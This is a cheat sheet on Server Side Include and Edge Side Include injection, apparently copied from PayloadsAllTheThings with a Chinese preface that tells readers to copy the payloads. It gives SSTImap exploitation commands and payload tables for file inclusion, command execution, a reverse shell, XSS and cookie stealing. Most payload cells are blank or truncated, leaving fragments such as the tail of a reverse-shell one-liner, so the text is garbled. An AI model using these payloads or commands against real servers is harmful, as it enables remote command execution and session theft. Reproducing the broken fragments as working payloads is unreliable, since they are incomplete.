# SSI 注入（Server Side Include Injection）

> 来源：PayloadsAllTheThings · MIT · 路径 `Server Side Include Injection/`
> 用法：先看「入口/触发」→ 抄载荷 → 用「验证」一节的判据确认，别把「载荷能发出去」当成漏洞成立。
> Server Side Includes (SSI) are directives that are placed in HTML pages and evaluated on the server while the pages are being served. They let you add dynamically generated content to an existing HTML page, without having to serve the entire page via a CGI program, or other dynamic technology.

## Tools

* [vladko312/SSTImap](https://github.com/vladko312/SSTImap) - Automatic SSTI detection tool with interactive interface based on [epinna/tplmap](https://github.com/epinna/tplmap), supports SSI detection and exploitation with `--legacy` or `-e SSI`

  ```bash
  python3 ./sstimap.py -u 'https://example.com/page?name=John' --legacy -s
  python3 ./sstimap.py -i -u 'https://example.com/page?name=Vulnerable*&message=My_message' -l 5 -e SSI
  python3 ./sstimap.py -i --legacy -A -m POST -l 5 -H 'Authorization: Basic bG9naW46c2VjcmV0X3Bhc3N3b3Jk'
  ```

## Methodology

SSI Injection occurs when an attacker can input Server Side Include directives into a web application. SSIs are directives that can include files, execute commands, or print environment variables/attributes. If user input is not properly sanitized within an SSI context, this input can be used to manipulate server-side behavior and access sensitive information or execute commands.

SSI format: ``

| Description             | Payload                                                                               |
| ----------------------- | ------------------------------------------------------------------------------------- |
| Print the date          | ``                                                      |
| Print the document name | ``                                                   |
| Print all the variables | ``                                                                   |
| Setting variables       | ``                                                |
| Include a file          | ``                                                 |
| Include a file          | ``                                              |
| Execute commands        | ``                                                              |
| Reverse shell           | `/tmp/f;rm /tmp/f" -->` |

## Edge Side Inclusion

HTTP surrogates cannot differentiate between genuine ESI tags from the upstream server and malicious ones embedded in the HTTP response. This means that if an attacker manages to inject ESI tags into the HTTP response, the surrogate will process and evaluate them without question, assuming they are legitimate tags originating from the upstream server.

Some surrogates will require ESI handling to be signaled in the Surrogate-Control HTTP header.

```ps1
Surrogate-Control: content="ESI/1.0"
```

| Description        | Payload                                                                                       |
| ------------------ | --------------------------------------------------------------------------------------------- |
| Blind detection    | ``                                              |
| XSS                | ``                              |
| Cookie stealer     | ``          |
| Include a file     | ``                                                         |
| Display debug info | ``                                                                                |
| Add header         | ``                          |
| Inline fragment    | `prompt('XSS')` |

| Software                     |  Includes | Vars |  Cookies | Upstream Headers Required | Host Whitelist |
| ---------------------------- | --------- | ---- | -------- | ------------------------- | -------------- |
| Squid3                       | Yes       | Yes  | Yes      | Yes                       | No             |
| Varnish Cache                | Yes       | No   | No       | Yes                       | Yes            |
| Fastly                       | Yes       | No   | No       | No                        | Yes            |
| Akamai ESI Test Server (ETS) | Yes       | Yes  | Yes      | No                        | No             |
| NodeJS' esi                  | Yes       | Yes  | Yes      | No                        | No             |
| NodeJS' nodesi               | Yes       | No   | No       | No                        | Optional       |

## References

* [Beyond XSS: Edge Side Include Injection - Louis Dion-Marcil - April 3, 2018](https://web.archive.org/web/20190321030437/https://www.gosecure.net/blog/2018/04/03/beyond-xss-edge-side-include-injection)
* [DEF CON 26 - Edge Side Include Injection Abusing Caching Servers into SSRF - ldionmarcil - October 23, 2018](https://web.archive.org/web/20250916100719/https://www.youtube.com/watch?v=VUZGZnpSg8I)
* [ESI Injection Part 2: Abusing specific implementations - Philippe Arteau - May 2, 2019](https://web.archive.org/web/20260208231729/https://gosecure.ai/blog/2019/05/02/esi-injection-part-2-abusing-specific-implementations)
* [Exploiting Server Side Include Injection - n00py - August 15, 2017](https://web.archive.org/web/20260115183939/https://www.n00py.io/2017/08/exploiting-server-side-include-injection/)
* [Server Side Inclusion/Edge Side Inclusion Injection - HackTricks - July 19, 2024](https://web.archive.org/web/20210615171520/https://book.hacktricks.xyz/pentesting-web/server-side-inclusion-edge-side-inclusion-injection)
* [Server-Side Includes (SSI) Injection - Weilin Zhong, Nsrav - December 4, 2019](https://web.archive.org/web/20220123033237/https://owasp.org/www-community/attacks/Server-Side_Includes_(SSI)_Injection)